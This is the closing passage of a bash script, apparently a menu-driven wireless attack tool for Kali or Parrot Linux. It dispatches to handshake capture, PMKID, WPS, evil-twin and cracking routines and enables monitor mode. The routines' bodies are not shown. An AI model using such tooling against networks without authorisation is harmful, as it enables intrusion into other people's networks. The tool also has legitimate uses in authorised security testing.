            1) scan_networks ;;
            2) select_target ;;
            3) capture_handshake ;;
            4) pmkid_attack ;;
            5) wps_attack ;;
            6) evil_twin_simulation ;;
            7) crack_handshake ;;
            8) analyze_security ;;
            9) generate_report ;;
            d)
                print_section "Debug Information"
                echo "Interface: $WIFI_INTERFACE"
                echo "Monitor: $MON_INTERFACE"
                echo "Target: $TARGET_BSSID"
                echo "ESSID: $TARGET_ESSID"
                echo "Channel: $TARGET_CHANNEL"
                echo "Work Dir: $WORK_DIR"
                echo "Handshake: $HANDSHAKE_FILE"
                echo "PMKID: $PMKID_FILE"
                ;;
            c) 
                cleanup
                exit 0
                ;;
            q)
                print_warning "Quick exit - may leave processes running"
                exit 0
                ;;
            *) print_error "Invalid selection" ;;
        esac
        
        echo ""
        read -rp "Press Enter to continue..."
    done
}

main() {
    print_banner
    
    # Check if running in right environment
    if [[ -f "/etc/os-release" ]]; then
        if grep -qi "kali\|parrot" /etc/os-release; then
            print_success "Running on security distribution"
        else
            print_warning "Not running on Kali/Parrot - some tools may not work"
        fi
    fi
    
    check_root
    check_dependencies
    
    # Trap signals for cleanup
    trap 'print_error "Interrupted!"; cleanup; exit 1' INT TERM
    trap 'cleanup' EXIT
    
    select_interface
    enable_monitor_mode
    initialize_environment
    
    # Initial scan
    if scan_networks 30; then
        show_menu
    else
        print_error "No networks found. Exiting."
        exit 1
    fi
}

# Run main function
if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    main
fi